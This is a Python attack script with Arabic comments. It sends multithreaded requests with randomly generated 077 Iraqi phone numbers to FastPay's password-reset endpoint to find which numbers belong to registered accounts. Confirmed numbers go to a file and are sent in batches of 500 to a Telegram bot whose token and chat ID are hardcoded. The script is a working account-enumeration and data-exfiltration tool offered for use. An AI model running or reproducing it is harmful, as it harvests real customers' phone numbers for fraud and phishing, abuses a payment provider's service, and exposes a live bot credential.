import concurrent.futures, requests, uuid, time, random, os

# --- البيانات السرية المعتمدة ---
TOKEN = "8546449196:AAGWaPLHn8KH_ZIYAt88OqjpCh3Lgvd0rkI"
CHAT_ID = "7554051441" # تم التحديث بناءً على أمرك
BATCH_SIZE = 500
THREADS = 50 
PREFIX = "077"
TEMP_FILE = "hits.txt"

def send_to_tg(msg, is_file=False):
    url = f"https://api.telegram.org/bot{TOKEN}/"
    try:
        if is_file:
            with open(TEMP_FILE, "rb") as f:
                requests.post(url + "sendDocument", 
                              data={"chat_id": CHAT_ID, "caption": "🎯 دفعة صيد جديدة سيدي (500 رقم)"}, 
                              files={"document": f})
        else:
            requests.post(url + "sendMessage", 
                          data={"chat_id": CHAT_ID, "text": msg, "parse_mode": "Markdown"})
    except: pass

def check(num):
    url = "https://apigw-personal.fast-pay.iq/api/v2/auth/forgot-password/verify-mobile-number"
    headers = {
        "App-request-id": str(uuid.uuid4()), 
        "device-id": str(uuid.uuid4()), 
        "User-Agent": "Fastpay/2.0 (Android; 12)"
    }
    try:
        phone = "+964" + num[1:]
        r = requests.post(url, json={"mobile_number": phone, "sms_platform": "sms"}, headers=headers, timeout=10)
        if "registered" in r.text.lower():
            with open(TEMP_FILE, "a") as f: f.write(phone + "\n")
    except: pass

def start():
    send_to_tg("🚀 *المنظومة انطلقت سيدي.. تم ربط البوت بـ حسابك بنجاح.*")
    while True:
        # توليد 2000 رقم عشوائي في كل دورة فحص
        targets = [f"{PREFIX}{''.join(str(random.randint(0,9)) for _ in range(8))}" for _ in range(2000)]
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as ex:
            ex.map(check, targets)
        
        # فحص إذا وصل العدد للحد المطلوب للإرسال
        if os.path.exists(TEMP_FILE):
            with open(TEMP_FILE, "r") as f:
                if len(f.readlines()) >= BATCH_SIZE:
                    send_to_tg(None, True)
                    open(TEMP_FILE, "w").close() # تصفير الملف للبدء من جديد
        
        time.sleep(1)

if __name__ == "__main__":
    start()